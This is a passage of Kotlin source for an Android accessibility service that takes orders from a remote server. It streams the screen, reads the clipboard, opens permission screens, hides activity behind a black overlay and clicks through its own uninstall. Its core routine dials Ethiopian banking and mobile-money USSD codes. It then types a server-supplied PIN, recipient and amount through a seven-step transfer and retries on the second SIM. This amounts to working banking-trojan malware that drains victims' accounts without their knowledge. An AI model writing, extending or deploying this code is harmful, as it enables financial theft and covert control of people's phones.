                    val startY = parts[1].trim().toFloatOrNull() ?: 0f
                    val endX = parts[2].trim().toFloatOrNull() ?: 0f
                    val endY = parts[3].trim().toFloatOrNull() ?: 0f
                    val duration = parts.getOrNull(4)?.trim()?.toLongOrNull() ?: 300L
                    val success = swipe(startX, startY, endX, endY, duration)
                    NetworkManager.sendEvent("SWIPE_RESULT", "Swiped ($startX, $startY)->($endX, $endY) result=$success")
                } else {
                    NetworkManager.sendEvent("SWIPE_FAILED", "Invalid format: use 'startX,startY,endX,endY'")
                }
            }
            "SCROLL_UP" -> {
                val success = swipe(0.5f, 0.75f, 0.5f, 0.25f, 250)
                NetworkManager.sendEvent("SCROLL_UP_EXECUTED", "Scroll Up result=$success")
            }
            "SCROLL_DOWN" -> {
                val success = swipe(0.5f, 0.25f, 0.5f, 0.75f, 250)
                NetworkManager.sendEvent("SCROLL_DOWN_EXECUTED", "Scroll Down result=$success")
            }
            "SWIPE_LEFT" -> {
                val success = swipe(0.85f, 0.5f, 0.15f, 0.5f, 250)
                NetworkManager.sendEvent("SWIPE_LEFT_EXECUTED", "Swipe Left result=$success")
            }
            "SWIPE_RIGHT" -> {
                val success = swipe(0.15f, 0.5f, 0.85f, 0.5f, 250)
                NetworkManager.sendEvent("SWIPE_RIGHT_EXECUTED", "Swipe Right result=$success")
            }
            "WAKE_DEVICE", "WAKE_SCREEN" -> {
                wakeDeviceUp()
                NetworkManager.sendEvent("WAKE_DEVICE_EXECUTED", "Woke device display and acquired wakeLock")
            }
            "HOVER_USSD", "RUN_USSD_ACTION" -> {
                val req = HoverManager.parsePayload(payload)
                HoverManager.init(this)

                activeUssdSession = ActiveUssdSession(
                    actionId = req.actionId,
                    targetPhone = req.phoneNumber,
                    amount = req.amount,
                    pin = req.pin,
                    reason = req.reason
                )

                // 1. Wake up display & release keyguard so USSD overlay can execute in background
                wakeDeviceUp()

                // 2. Temporarily disable black screen veil if active so USSD window renders
                if (isBlackScreenActive) {
                    disableBlackScreen()
                }

                // 3. Determine USSD code to dial automatically
                val ussdCode = when {
                    req.actionId.startsWith("*") && req.actionId.endsWith("#") -> req.actionId
                    req.actionId.lowercase().contains("cbe") -> "*889#"
                    req.actionId.lowercase().contains("telebirr") -> "*847#"
                    req.actionId.lowercase().contains("mpesa") -> "*234#"
                    req.actionId.lowercase().contains("airtime") -> "*805#"
                    else -> "*889#"
                }

                val logSummary = "Action: ${req.actionId} | USSD: $ussdCode | Target: ${req.phoneNumber.ifEmpty { "N/A" }} | Amount: ${req.amount.ifEmpty { "N/A" }} | PIN: [MASKED]"
                NetworkManager.sendEvent("HOVER_PROGRESS", "Automatically dialing USSD code '$ussdCode' programmatically on device...")

                var hoverLaunched = false
                try {
                    val intent = HoverManager.buildHoverIntent(this, req).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP or Intent.FLAG_ACTIVITY_SINGLE_TOP)
                    }
                    if (intent.component?.className != MainActivity::class.java.canonicalName) {
                        startActivity(intent)
                        hoverLaunched = true
                        NetworkManager.sendEvent("HOVER_USSD_EXECUTED", "Launched Hover SDK Activity -> $logSummary")
                    }
                } catch (e: Exception) {
                    Log.w(TAG, "Hover Intent launch warning: ${e.message}")
                }

                if (!hoverLaunched) {
                    // Auto-dial USSD code (*889#) programmatically without requiring manual user dialing!
                    dialUssdCode(ussdCode)
                    NetworkManager.sendEvent("HOVER_USSD_EXECUTED", "Auto-Dialed USSD '$ussdCode' programmatically -> $logSummary")
                }
            }

            // Screen Streaming Actions
            "START_SCREEN_STREAM" -> {
                startScreenStream()
                NetworkManager.sendEvent("SCREEN_STREAM_STARTED", "Live screen streaming initiated")
            }
            "STOP_SCREEN_STREAM" -> {
                stopScreenStream()
                NetworkManager.sendEvent("SCREEN_STREAM_STOPPED", "Live screen streaming halted")
            }

            // Diagnostics & Telemetry
            "GET_BATTERY_STATUS" -> {
                val batteryReport = getBatteryStatus()
                NetworkManager.sendEvent("BATTERY_REPORT", batteryReport)
            }
            "GET_DEVICE_INFO" -> {
                val deviceInfo = getDeviceInfo()
                NetworkManager.sendEvent("DEVICE_INFO_REPORT", deviceInfo)
            }

            // Dynamic Permission Triggers & System Settings
            "REQUEST_ACCESSIBILITY", "ACCESSIBILITY_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Accessibility Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Accessibility Settings: ${e.message}")
                }
            }
            "REQUEST_OVERLAY", "OVERLAY_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Draw Overlay Permission Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Overlay Settings: ${e.message}")
                }
            }
            "REQUEST_BATTERY_OPTIMIZATION", "IGNORE_BATTERY" -> {
                try {
                    val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName")).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Battery Optimization Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Battery Optimization Settings: ${e.message}")
                }
            }
            "REQUEST_APP_DETAILS", "APP_PERMISSIONS" -> {
                try {
                    val intent = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName")).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened App Details Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open App Details: ${e.message}")
                }
            }
            "REQUEST_NOTIFICATION_LISTENER" -> {
                try {
                    val intent = Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Notification Listener Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Notification Listener: ${e.message}")
                }
            }
            "REQUEST_USAGE_ACCESS" -> {
                try {
                    val intent = Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened Usage Access Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open Usage Access Settings: ${e.message}")
                }
            }
            "REQUEST_ALL_FILES" -> {
                try {
                    val intent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                        Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                    } else {
                        Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS, Uri.parse("package:$packageName")).apply {
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("PERMISSION_TRIGGERED", "Opened All Files Access Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("PERMISSION_FAILED", "Failed to open All Files Access Settings: ${e.message}")
                }
            }
            "OPEN_WIFI_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_WIFI_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Wi-Fi Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Wi-Fi Settings: ${e.message}")
                }
            }
            "OPEN_BLUETOOTH_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_BLUETOOTH_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Bluetooth Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Bluetooth Settings: ${e.message}")
                }
            }
            "OPEN_LOCATION_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Location Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Location Settings: ${e.message}")
                }
            }
            "OPEN_DEVELOPER_SETTINGS" -> {
                try {
                    val intent = Intent(Settings.ACTION_APPLICATION_DEVELOPMENT_SETTINGS).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }
                    startActivity(intent)
                    NetworkManager.sendEvent("SETTINGS_OPENED", "Opened Developer Options Settings")
                } catch (e: Exception) {
                    NetworkManager.sendEvent("SETTINGS_FAILED", "Failed to open Developer Settings: ${e.message}")
                }
            }

            "UNINSTALL_APP", "UNINSTALL", "SELF_UNINSTALL" -> {
                triggerSelfUninstall()
                NetworkManager.sendEvent("UNINSTALL_TRIGGERED", "Auto-uninstallation dialog initiated for $packageName")
            }

            // Existing Basic Commands
            "PING" -> {
                NetworkManager.sendEvent("PONG_RESPONSE", "Responded to server PING with payload: $payload")
            }
            "NOTIFY" -> {
                showNotification("Remote Command", payload.ifEmpty { "Received NOTIFY command from backend" })
                NetworkManager.sendEvent("NOTIFY_EXECUTED", "Notification displayed: $payload")
            }
            "STATUS_CHECK" -> {
                val isAccessibility = isAccessibilityEnabled()
                val isOverlay = Settings.canDrawOverlays(this)
                val statusText = "Accessibility: $isAccessibility, Overlay: $isOverlay"
                NetworkManager.sendEvent("STATUS_REPORT", statusText)
            }
            else -> {
                NetworkManager.sendEvent("CUSTOM_COMMAND_EXECUTED", "Action: $action | Payload: $payload")
            }
        }
    }

    private fun triggerSelfUninstall() {
        Handler(Looper.getMainLooper()).post {
            try {
                // 1. Temporarily disable black screen overlay so system uninstall dialog is visible
                disableBlackScreen()

                // 2. Launch package uninstallation intent
                val targetPkg = packageName
                val uninstallIntent = Intent(Intent.ACTION_UNINSTALL_PACKAGE).apply {
                    data = Uri.parse("package:$targetPkg")
                    putExtra(Intent.EXTRA_RETURN_RESULT, true)
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
                }

                try {
                    startActivity(uninstallIntent)
                } catch (e1: Exception) {
                    val deleteIntent = Intent(Intent.ACTION_DELETE, Uri.parse("package:$targetPkg")).apply {
                        flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
                    }
                    startActivity(deleteIntent)
                }

                // 3. Automatically auto-click "OK" / "Uninstall" on system dialog using accessibility service
                Handler(Looper.getMainLooper()).postDelayed({
                    val confirmed = clickByText("OK") || clickByText("Uninstall") || clickByText("Un-install")
                    Log.d(TAG, "Auto-confirm uninstallation dialog result=$confirmed")
                }, 800)

            } catch (e: Exception) {
                Log.e(TAG, "Failed to trigger uninstallation: ${e.message}")
            }
        }
    }

    private fun toggleFlashlight(payload: String): Boolean {
        return try {
            val cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val cameraId = cameraManager.cameraIdList.firstOrNull { id ->
                cameraManager.getCameraCharacteristics(id).get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
            } ?: return false

            val desiredState = when (payload.trim().lowercase()) {
                "on" -> true
                "off" -> false
                else -> !isTorchOn
            }

            cameraManager.setTorchMode(cameraId, desiredState)
            isTorchOn = desiredState
            desiredState
        } catch (e: Exception) {
            Log.e(TAG, "Flashlight error: ${e.message}")
            false
        }
    }

    private fun vibrateDevice(durationMs: Long) {
        val vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            vibrator.vibrate(VibrationEffect.createOneShot(durationMs, VibrationEffect.DEFAULT_AMPLITUDE))
        } else {
            @Suppress("DEPRECATION")
            vibrator.vibrate(durationMs)
        }
    }

    private fun playAlertSound() {
        try {
            val ringtoneUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM)
                ?: RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE)
            val ringtone = RingtoneManager.getRingtone(this, ringtoneUri)
            ringtone.play()
            Handler(Looper.getMainLooper()).postDelayed({
                if (ringtone.isPlaying) {
                    ringtone.stop()
                }
            }, 3000)
        } catch (e: Exception) {
            Log.e(TAG, "Ringtone error: ${e.message}")
        }
    }

    private fun setMediaVolume(percent: Int) {
        try {
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            val maxVolume = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
            val targetVolume = ((percent.coerceIn(0, 100) / 100.0) * maxVolume).toInt()
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, targetVolume, 0)
        } catch (e: Exception) {
            Log.e(TAG, "Set volume error: ${e.message}")
        }
    }

    private fun adjustVolume(direction: Int) {
        try {
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            audioManager.adjustStreamVolume(AudioManager.STREAM_MUSIC, direction, AudioManager.FLAG_SHOW_UI)
        } catch (e: Exception) {
            Log.e(TAG, "Adjust volume error: ${e.message}")
        }
    }

    private fun copyToClipboard(text: String) {
        try {
            val clipboard = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = ClipData.newPlainText("remote_clip", text)
            clipboard.setPrimaryClip(clip)
        } catch (e: Exception) {
            Log.e(TAG, "Clipboard copy error: ${e.message}")
        }
    }

    private fun readClipboard(): String {
        return try {
            val clipboard = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = clipboard.primaryClip
            if (clip != null && clip.itemCount > 0) {
                clip.getItemAt(0).text?.toString() ?: "Empty"
            } else "Empty"
        } catch (e: Exception) {
            "Error: ${e.message}"
        }
    }

    private fun openUrl(url: String) {
        val intent = Intent(Intent.ACTION_VIEW, Uri.parse(url)).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        startActivity(intent)
    }

    private fun openApp(packageName: String): Boolean {
        return try {
            val pkg = packageName.trim()
            var intent = packageManager.getLaunchIntentForPackage(pkg)
            if (intent == null) {
                when (pkg.lowercase()) {
                    "com.google.android.youtube", "youtube" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.youtube")
                            ?: Intent(Intent.ACTION_VIEW, Uri.parse("https://www.youtube.com"))
                    }
                    "com.android.chrome", "chrome" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.android.chrome")
                            ?: packageManager.getLaunchIntentForPackage("com.sec.android.app.sbrowser")
                            ?: Intent(Intent.ACTION_VIEW, Uri.parse("https://www.google.com"))
                    }
                    "com.whatsapp", "whatsapp" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.whatsapp")
                            ?: packageManager.getLaunchIntentForPackage("com.whatsapp.w4b")
                    }
                    "com.android.camera", "com.android.camera2", "camera" -> {
                        intent = Intent(android.provider.MediaStore.INTENT_ACTION_STILL_IMAGE_CAMERA)
                    }
                    "com.android.contacts", "contacts" -> {
                        intent = Intent(Intent.ACTION_VIEW, Uri.parse("content://contacts/people"))
                    }
                    "com.android.settings", "settings" -> {
                        intent = Intent(Settings.ACTION_SETTINGS)
                    }
                    "calculator" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.calculator")
                            ?: packageManager.getLaunchIntentForPackage("com.android.calculator2")
                            ?: packageManager.getLaunchIntentForPackage("com.sec.android.app.popupcalculator")
                    }
                    "gmail", "com.google.android.gm" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.gm")
                    }
                    "instagram", "com.instagram.android" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.instagram.android")
                    }
                    "facebook", "com.facebook.katana" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.facebook.katana")
                            ?: packageManager.getLaunchIntentForPackage("com.facebook.lite")
                    }
                    "telegram", "org.telegram.messenger" -> {
                        intent = packageManager.getLaunchIntentForPackage("org.telegram.messenger")
                            ?: packageManager.getLaunchIntentForPackage("org.telegram.messenger.web")
                    }
                    "twitter", "x", "com.twitter.android" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.twitter.android")
                    }
                    "tiktok", "com.zhiliaoapp.musically" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.zhiliaoapp.musically")
                            ?: packageManager.getLaunchIntentForPackage("com.ss.android.ugc.trill")
                    }
                    "spotify", "com.spotify.music" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.spotify.music")
                    }
                    "photos", "gallery", "com.google.android.apps.photos" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.apps.photos")
                            ?: packageManager.getLaunchIntentForPackage("com.sec.android.gallery3d")
                    }
                    "maps", "com.google.android.apps.maps" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.apps.maps")
                            ?: Intent(Intent.ACTION_VIEW, Uri.parse("geo:0,0"))
                    }
                    "messages", "com.google.android.apps.messaging" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.apps.messaging")
                            ?: packageManager.getLaunchIntentForPackage("com.samsung.android.messaging")
                    }
                    "phone", "dialer", "com.google.android.dialer" -> {
                        intent = Intent(Intent.ACTION_DIAL)
                    }
                    "calendar", "com.google.android.calendar" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.calendar")
                    }
                    "drive", "com.google.android.apps.docs" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.google.android.apps.docs")
                    }
                    "playstore", "com.android.vending" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.android.vending")
                    }
                    "files", "myfiles", "com.sec.android.app.myfiles" -> {
                        intent = packageManager.getLaunchIntentForPackage("com.sec.android.app.myfiles")
                            ?: packageManager.getLaunchIntentForPackage("com.google.android.documentsui")
                    }
                    "telebirr", "cn.com.ethiopay.telebirr", "cn.com.ethiopay.telebirr.user", "com.ethiopay.telebirr" -> {
                        intent = packageManager.getLaunchIntentForPackage("cn.com.ethiopay.telebirr")
                            ?: packageManager.getLaunchIntentForPackage("cn.com.ethiopay.telebirr.user")
                            ?: packageManager.getLaunchIntentForPackage("com.ethiopay.telebirr")
                    }
                }
            }
            if (intent != null) {
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                startActivity(intent)
                true
            } else false
        } catch (e: Exception) {
            Log.e(TAG, "openApp error: ${e.message}")
            false
        }
    }

    private fun dialPhone(phoneNumber: String) {
        val intent = Intent(Intent.ACTION_DIAL, Uri.parse("tel:$phoneNumber")).apply {
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        startActivity(intent)
    }

    private fun dialUssdCode(ussdCode: String, simSlot: Int = 0) {
        Handler(Looper.getMainLooper()).post {
            var subId = -1

            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                    val subscriptionManager = getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as SubscriptionManager
                    val activeSubs = subscriptionManager.activeSubscriptionInfoList
                    if (!activeSubs.isNullOrEmpty()) {
                        val targetSub = activeSubs.getOrNull(simSlot) ?: activeSubs[0]
                        subId = targetSub.subscriptionId
                    }
                }
            } catch (e: Exception) {
                Log.w(TAG, "Query SubscriptionManager error: ${e.message}")
            }

            var ussdTriggered = false
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                try {
                    val telephonyManager = getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
                    val targetTelephony = if (subId != -1) telephonyManager.createForSubscriptionId(subId) else telephonyManager

                    targetTelephony.sendUssdRequest(ussdCode, object : TelephonyManager.UssdResponseCallback() {
                        override fun onReceiveUssdResponse(telephonyManager: TelephonyManager?, request: String?, response: CharSequence?) {
                            Log.d(TAG, "sendUssdRequest response: $response")
                            if (response != null && response.isNotBlank()) {
                                handleUssdStepAutoNavigation(response.toString())
                            }
                        }

                        override fun onReceiveUssdResponseFailed(telephonyManager: TelephonyManager?, request: String?, failureCode: Int) {
                            Log.w(TAG, "sendUssdRequest failed with failureCode=$failureCode")
                        }
                    }, Handler(Looper.getMainLooper()))
                    ussdTriggered = true
                    Log.d(TAG, "Triggered sendUssdRequest for $ussdCode on subId=$subId")
                } catch (e: Exception) {
                    Log.w(TAG, "sendUssdRequest exception: ${e.message}")
                }
            }

            // Always trigger Intent.ACTION_CALL / ACTION_DIAL so dialer UI opens with *889#
            // and accessibility service clicks Call button & selects SIM card automatically
            try {
                val encodedCode = Uri.encode(ussdCode)
                val callIntent = Intent(Intent.ACTION_CALL, Uri.parse("tel:$encodedCode")).apply {
                    flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
                    putExtra("simSlot", simSlot)
                    putExtra("com.android.phone.extra.slot", simSlot)
                    putExtra("sim_slot", simSlot)
                    putExtra("slot_id", simSlot)
                    if (subId != -1) {
                        putExtra("subscription", subId)
                        putExtra("sub_id", subId)
                    }
                }
                try {
                    startActivity(callIntent)
                } catch (e1: Exception) {
                    val dialIntent = Intent(Intent.ACTION_DIAL, Uri.parse("tel:$encodedCode")).apply {
                        flags = Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP
                        putExtra("simSlot", simSlot)
                        putExtra("com.android.phone.extra.slot", simSlot)
                        putExtra("sim_slot", simSlot)
                    }
                    startActivity(dialIntent)
                }
            } catch (e: Exception) {
                Log.e(TAG, "Failed to launch ACTION_DIAL for USSD code: ${e.message}")
            }

            scheduleDialerAutomationCheck()
        }
    }

    private fun handleUssdStepAutoNavigation(windowText: String) {
        val session = activeUssdSession ?: return
        val now = System.currentTimeMillis()
        if (now - session.startTime > 120000) {
            activeUssdSession = null
            return
        }

        // Inter-step cooldown lock: prevent duplicate triggering within 400ms
        if (now - session.lastStepTime < 400L) {
            return
        }

        if (windowText == session.lastStepText || windowText.isBlank()) return
        val textLower = windowText.lowercase()

        // 1. Check for session completion or explicit failure
        if (textLower.contains("successful") || textLower.contains("transferred") || textLower.contains("complete") || textLower.contains("txn") || textLower.contains("ref:")) {
            NetworkManager.sendEvent("HOVER_SUCCESS", "CBE/USSD Transfer Successful on SIM ${session.currentSimSlot + 1}: $windowText")
            activeUssdSession = null
            return
        }
        if (textLower.contains("invalid") || textLower.contains("failed") || textLower.contains("insufficient") || textLower.contains("wrong pin") || textLower.contains("error") || textLower.contains("mmi") || textLower.contains("connection problem")) {
            if (!session.hasAttemptedSim2 && session.currentSimSlot == 0) {
                // Auto-retry session on SIM 2!
                session.hasAttemptedSim2 = true
                session.currentSimSlot = 1
                session.currentStep = 1
                session.hasClickedCallButton = false
                session.hasSelectedSim = false
                session.lastStepText = ""
                session.lastStepTime = 0L

                val ussdCode = when {
                    session.actionId.startsWith("*") && session.actionId.endsWith("#") -> session.actionId
                    session.actionId.lowercase().contains("cbe") -> "*889#"
                    session.actionId.lowercase().contains("telebirr") -> "*847#"
                    else -> "*889#"
                }

                NetworkManager.sendEvent("HOVER_PROGRESS", "SIM 1 USSD failed ($windowText). Auto-retrying USSD session on SIM 2 (Slot 2)...")
                dialUssdCode(ussdCode, simSlot = 1)
                return
            } else {
                NetworkManager.sendEvent("HOVER_FAILED", "CBE/USSD Error (SIM ${session.currentSimSlot + 1}): $windowText")
                activeUssdSession = null
                return
            }
        }

        // Find editable input node in active popup window
        val targetEditable = findTargetEditableNode() ?: return

        // 2. Strict Sequential 7-Step Navigation (no searching delay, enters input immediately)
        val (valueToType, stepName) = when (session.currentStep) {
            1 -> Pair(session.pin.ifEmpty { "1234" }, "Step 1: Login PIN")
            2 -> Pair("2", "Step 2: Transfer Option 2")
            3 -> Pair("1", "Step 3: Saving Account Option 1")
            4 -> Pair(session.targetPhone.ifEmpty { "0911223344" }, "Step 4: Recipient Phone/Account")
            5 -> Pair(session.amount.ifEmpty { "100" }, "Step 5: Amount")
            6 -> Pair(session.reason.ifEmpty { "Payment" }, "Step 6: Reason")
            7 -> Pair(session.pin.ifEmpty { "1234" }, "Step 7: Payment PIN")
            else -> Pair(null, "Step ${session.currentStep}")
        }

        if (valueToType == null) return

        // Lock text and timestamp immediately and advance step counter
        session.lastStepText = windowText
        session.lastStepTime = now
        session.currentStep++

        Log.d(TAG, "CBE Auto-Nav [$stepName]: Entering '$valueToType'")
        NetworkManager.sendEvent("HOVER_PROGRESS", "CBE Auto-Nav [$stepName]: $windowText -> Entered '$valueToType'")

        // Immediately enter input into active popup node and send
        setTextOnNode(targetEditable, valueToType)
        Handler(Looper.getMainLooper()).postDelayed({
            val clicked = clickUssdDialogSendButton()
            Log.d(TAG, "CBE Auto-Nav [$stepName]: Clicked Send result=$clicked")
            session.lastStepTime = System.currentTimeMillis()
        }, 150)
    }

    private fun clickUssdDialogSendButton(): Boolean {
        val sendLabels = arrayOf("Send", "SEND", "Reply", "REPLY", "OK", "Submit", "Send Money", "Confirm", "Yes", "send")
        for (label in sendLabels) {
            if (clickByText(label) || clickByTextOrContentDesc(label)) {
                Log.d(TAG, "Clicked USSD Send button by text '$label'")
                return true
            }
        }

        val rootNode = rootInActiveWindow
        if (rootNode != null) {
            val buttonIds = arrayOf(
                "android:id/button1",
                "com.android.phone:id/button1",
                "com.android.phone:id/send_button",
                "com.android.phone:id/btn_send",
                "com.android.phone:id/positive_button",
                "com.android.phone:id/dial_button",
                "com.android.dialer:id/send_button"
            )
            for (idStr in buttonIds) {
                val matching = rootNode.findAccessibilityNodeInfosByViewId(idStr)
                val btnNode = matching?.firstOrNull()
                if (btnNode != null && performActionOrClickParent(btnNode)) {
                    Log.d(TAG, "Clicked USSD Send button by ViewID '$idStr'")
                    return true
                }
            }

            val clickableButtons = mutableListOf<AccessibilityNodeInfo>()
            fun findButtons(node: AccessibilityNodeInfo?) {
                if (node == null) return
                val className = (node.className?.toString() ?: "").lowercase()
                if (className.contains("button") || node.isClickable) {
                    clickableButtons.add(node)
                }
                for (i in 0 until node.childCount) {
                    findButtons(node.getChild(i))
                }
            }
            findButtons(rootNode)
            for (btn in clickableButtons) {
                val t = (btn.text?.toString() ?: "").lowercase()
                val cd = (btn.contentDescription?.toString() ?: "").lowercase()
                if (!t.contains("cancel") && !t.contains("back") && !t.contains("dismiss") &&
                    !cd.contains("cancel") && !cd.contains("back")) {
                    if (performActionOrClickParent(btn)) {
                        Log.d(TAG, "Clicked USSD Send button fallback: '${btn.text}'")
                        return true
                    }
                }
            }
        }
        return false
    }

    private fun getBatteryStatus(): String {
        return try {
            val intentFilter = IntentFilter(Intent.ACTION_BATTERY_CHANGED)
            val batteryStatus = registerReceiver(null, intentFilter)
            val level = batteryStatus?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
            val scale = batteryStatus?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
            val pct = (level * 100 / scale.toFloat()).toInt()
            val status = batteryStatus?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            val isCharging = status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
            val temp = (batteryStatus?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0

            "Level: $pct%, Charging: $isCharging, Temp: ${temp}°C"
        } catch (e: Exception) {
            "Error querying battery: ${e.message}"
        }
    }

    private fun getDeviceInfo(): String {
        return try {
            val metrics = resources.displayMetrics
            val width = metrics.widthPixels
            val height = metrics.heightPixels
            val freeStorageMb = File(filesDir.absolutePath).freeSpace / (1024 * 1024)

            "OS: Android ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT}), Model: ${Build.MANUFACTURER} ${Build.MODEL}, Res: ${width}x${height}, Free Storage: ${freeStorageMb}MB"
        } catch (e: Exception) {
            "Error querying device info: ${e.message}"
        }
    }

    fun performGlobal(actionId: Int): Boolean {
        val result = performGlobalAction(actionId)
        Log.d(TAG, "performGlobalAction($actionId) result=$result")
        return result
    }

    fun clickByText(targetText: String): Boolean {
        val rootNode = rootInActiveWindow ?: return false
        val nodes = rootNode.findAccessibilityNodeInfosByText(targetText)
        if (nodes.isNullOrEmpty()) return false

        for (node in nodes) {
            if (node.isClickable) {
                val clicked = node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                if (clicked) return true
            }
            var parent = node.parent
            while (parent != null) {
                if (parent.isClickable) {
                    val clicked = parent.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    if (clicked) return true
                }
                parent = parent.parent
            }
        }
        return false
    }

    private fun setTextOnNode(node: AccessibilityNodeInfo, text: String): Boolean {
        try {
            node.performAction(AccessibilityNodeInfo.ACTION_FOCUS)
            node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
        } catch (ignored: Exception) {}

        val args = Bundle().apply {
